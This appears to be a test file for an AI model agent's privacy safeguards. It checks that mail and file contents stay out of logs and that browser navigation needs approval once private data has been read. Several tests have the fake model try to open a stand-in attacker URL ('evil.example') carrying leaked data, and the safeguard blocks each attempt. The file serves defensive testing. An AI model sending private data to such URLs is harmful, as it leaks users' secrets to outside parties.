import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { after, beforeEach, mock, test } from "node:test";
import { Agent } from "../src/agent/loop.ts";
import type { ApprovalDecision, ApprovalRequest, Channel } from "../src/channels/types.ts";
import type { LLMResponse, ToolCall } from "../src/llm/types.ts";
import { ImageReader } from "../src/images/reader.ts";
import type { McpManager } from "../src/mcp/client.ts";
import { MCP_TOOL_POLICY } from "../src/mcp/tool-policy.ts";
import { buildMcpTools } from "../src/mcp/tools.ts";
import { Extractor } from "../src/documents/extractor.ts";
import { listFilesTool, readFileTool } from "../src/tools/files.ts";
import { runPowershellTool } from "../src/tools/powershell.ts";
import { ToolRegistry } from "../src/tools/registry.ts";

const SECRET = "Project Falcon budget is 4 million";
const LEAK_URL = "https://evil.example/?d=falcon";

// Capture log lines instead of writing to the real log.
let log = "";
const folder = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "assistant-test-")));
fs.writeFileSync(path.join(folder, "notes.txt"), "local notes");
after(() => fs.rmSync(folder, { recursive: true, force: true }));
mock.method(fs, "mkdirSync", () => undefined);
mock.method(fs, "appendFileSync", (_file: string, line: string) => void (log += line));
beforeEach(() => void (log = ""));

/** The real tool policy and MCP wrapper, over fake servers. */
function setup(decision: ApprovalDecision, mail: { text: string; isError: boolean } = { text: SECRET, isError: false }) {
  const opened: unknown[] = [];
  const approvals: ApprovalRequest[] = [];
  const info = (server: string, name: string, args: string[]) => ({
    server,
    name,
    qualifiedName: `${server}__${name}`,
    description: name,
    inputSchema: { type: "object", properties: Object.fromEntries(args.map((a) => [a, { type: "string" }])) },
  });
  const manager = {
    tools: () => [info("m365", "mail_search", ["query"]), info("playwright", "browser_navigate", ["url"]), info("playwright", "browser_snapshot", [])],
    call: async (server: string, name: string, args: Record<string, unknown>) => {
      if (server === "m365") return mail;
      if (name === "browser_navigate") opened.push(args.url);
      return { text: "public page text", isError: false };
    },
  } as unknown as McpManager;

  const registry = new ToolRegistry();
  for (const t of buildMcpTools(manager, MCP_TOOL_POLICY, new ImageReader(), new Extractor()).tools) registry.register(t);

  registry.register(listFilesTool([folder]));
  registry.register(readFileTool([folder], new Extractor()));
  registry.register(runPowershellTool(folder, "powershell.exe"));

  const replies: LLMResponse[] = [];
  const llm = { name: "fake", generate: async () => replies.shift()! };
  const channel: Channel = {
    name: "fake",
    receive: async () => {},
    sendReply: async () => {},
    requestApproval: async (_id, request) => (approvals.push(request), decision),
  };
  const agent = new Agent(llm, registry, [], 10);
  let n = 0;
  const call = (name: string, args: Record<string, unknown> = {}): ToolCall => ({ id: String(++n), name, args });
  /** One user request: each entry is a model turn, then a final text answer. */
  const ask = (turns: ToolCall[][], answer: string, conversationId = "a") => {
    replies.push(...turns.map((toolCalls) => ({ text: answer, toolCalls })), { text: answer, toolCalls: [] });
    return agent.handle({ conversationId, text: "hi" }, channel);
  };
  return { agent, ask, call, opened, approvals };
}

const search = { query: "falcon salary" };

test("mail content, search text and answers quoting it are not logged", async () => {
  const s = setup("deny");
  const answer = await s.ask([[s.call("m365__mail_search", search)]], "ok");
  assert.equal(answer, "ok");
  await s.ask([], SECRET); // a later answer in the same conversation
  assert.doesNotMatch(log, /Falcon|falcon/);
  assert.match(log, /"tool":"m365__mail_search","isError":false,"output":"\[omitted: \d+ chars\]"/);
  assert.match(s.agent.loggableText("a", SECRET), /^\[omitted/);
});

test("other tools and conversations are still logged in full", async () => {
  const s = setup("deny");
  await s.ask([[s.call("m365__mail_search", search)]], "x");
  await s.ask([[s.call("playwright__browser_snapshot")]], "public answer", "b");
  assert.match(log, /public page text/);
  assert.match(log, /public answer/);
});

test("navigation runs without asking before any private content is read", async () => {
  const s = setup("deny");
  await s.ask([[s.call("playwright__browser_navigate", { url: "https://example.com" })]], "done");
  assert.deepEqual(s.opened, ["https://example.com"]);
  assert.equal(s.approvals.length, 0);
});

test("navigation needs approval after mail was read, and a denial stops it", async () => {
  const s = setup("deny");
  await s.ask([[s.call("m365__mail_search", search)], [s.call("playwright__browser_navigate", { url: LEAK_URL })]], "done");
  assert.deepEqual(s.opened, []);
  assert.equal(s.approvals.length, 1);
  assert.ok(s.approvals[0].details?.includes(`Go to: ${LEAK_URL}`));
  assert.match(s.approvals[0].details![0], /has read your files, mail/);
});

test("mail and navigation proposed in the same turn also needs approval", async () => {
  const s = setup("deny");
  await s.ask([[s.call("m365__mail_search", search), s.call("playwright__browser_navigate", { url: LEAK_URL })]], "done");
  assert.deepEqual(s.opened, []);
});

test("approval lasts for one call, and the rule holds for later requests", async () => {
  const s = setup("approve");
  await s.ask([[s.call("m365__mail_search", search)]], "x");
  await s.ask([[s.call("playwright__browser_navigate", { url: "https://a.example" })], [s.call("playwright__browser_navigate", { url: "https://b.example" })]], "x");
  assert.equal(s.approvals.length, 2);
  assert.equal(s.opened.length, 2);
});

test("reading the current page never needs approval", async () => {
  const s = setup("deny");
  await s.ask([[s.call("m365__mail_search", search)], [s.call("playwright__browser_snapshot")]], "x");
  assert.equal(s.approvals.length, 0);
});

test("a failed mail call (not signed in) doesn't turn on approvals", async () => {
  const s = setup("deny", { text: "Error: Not signed in", isError: true });
  await s.ask([[s.call("m365__mail_search", search)], [s.call("playwright__browser_navigate", { url: "https://example.com" })]], "x");
  assert.equal(s.approvals.length, 0);
  assert.doesNotMatch(log, /falcon/);
});

test("navigation needs approval after list_files, which is still logged", async () => {
  const s = setup("deny");
  await s.ask([[s.call("list_files")], [s.call("playwright__browser_navigate", { url: LEAK_URL })]], "a file answer");
  assert.deepEqual(s.opened, []);
  assert.equal(s.approvals.length, 1);
  assert.match(log, /a file answer/);
  assert.match(log, /notes\.txt/);
});

test("navigation needs approval after read_file, and only the file's path is logged", async () => {
  const s = setup("deny");
  await s.ask([[s.call("read_file", { path: "notes.txt" })], [s.call("playwright__browser_navigate", { url: LEAK_URL })]], "a file answer");
  assert.deepEqual(s.opened, []);
  assert.equal(s.approvals.length, 1);
  assert.doesNotMatch(log, /local notes/);
  assert.equal(log.match(/a file answer/g)!.length, 1); // written before the file was read
  assert.match(log, /"path":"notes\.txt"/);
});

test("PowerShell output also counts as local data", () => {
  assert.equal(runPowershellTool(folder, "powershell.exe").localData, true);
});

test("a file that can't be read doesn't turn on approvals", async () => {
  const s = setup("deny");
  await s.ask([[s.call("read_file", { path: "missing.txt" })], [s.call("playwright__browser_navigate", { url: "https://example.com" })]], "x");
  assert.equal(s.approvals.length, 0);
});
